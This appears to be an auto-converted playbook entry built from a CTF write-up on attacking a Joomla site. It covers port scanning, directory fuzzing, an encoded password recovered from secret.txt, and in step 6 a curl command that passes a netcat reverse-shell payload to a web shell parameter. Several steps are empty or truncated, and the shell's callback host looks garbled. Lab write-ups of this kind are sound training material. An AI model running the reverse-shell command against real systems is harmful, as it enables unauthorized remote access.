---
id: challenge-walkthrough-ecd5c1
name: Walkthrough (7f4c36)
description: 1, Recon page check When we direct to /administrator, we would be redirect to the dashboard of joomla But we still don't have valid credentials, I have tried default credentials admin:admin, but it didn't work. When I check the title of index page of http://{target_ip}/, I found some hints Cewl Curling site! So let's cewl it and try to get the valid credentials. All right, very sad, Still not work. We have to continue enumerate all the existed web-contents, such as the source code of pages. So just check it http://{target_ip}/secret.txt we get Q3VybGluZzIwMTgh, seems like a encoded password. J
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [ffuf, dirb, curl, netcat, python, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-34041bf7539b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-34041bf7539b.json` (`TECH-2E588F46909480ED`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 8a:d1:69:b4:90:20:3e:a7:b6:54:01:eb:68:30:3a:ca (RSA) | 256 9f:0b:c2:b2:0b:ad:8f:a1:4e:0b:f6:33:79:ef:fb:43 (ECDSA) |_ 256 c1:2a:35:44:30:0c:5b:56:6a:3f:a5:cc:64:66:d9:a9 (ED25519) 80/tcp open http Apache httpd 2.4.29 ((Ubuntu)) |_http-generator: Joomla! - Open Source Content Management |_http-title: Home |_http-server-header: Apache/2.4.29 (Ubuntu) Service Info: OS: Linu

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** whatweb http://{target_ip} http://{target_ip} [200 OK] Apache[2.4.29], Bootstrap, Cookies[c0548020854924e0aecd05ed9f5b672b], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.29 (Ubuntu)], HttpOnly[c0548020854924e0aecd05ed9f5b672b], IP[{target_ip}], JQuery, MetaGenerator[Joomla! - Open Source Content Management], PasswordField[password], Script[application/json], Title[Home]

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
ffuf -u http://{target_ip}/FUZZ -w /usr/share/wordlists/dirb/common.txt

administrator
bin
cache
components
images
includes
language
layouts
libraries
media
modules
plugins
templates
tmp
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact:

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: Hey this is the first post on this amazing website! Stay tuned for more amazing content! curling2018 for the win! - Floris

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
curl http://{target_ip}/index.php -G --data-urlencode 'pwn=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 443 >/tmp/f'
```

## Placeholders to review

`FUZZ`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
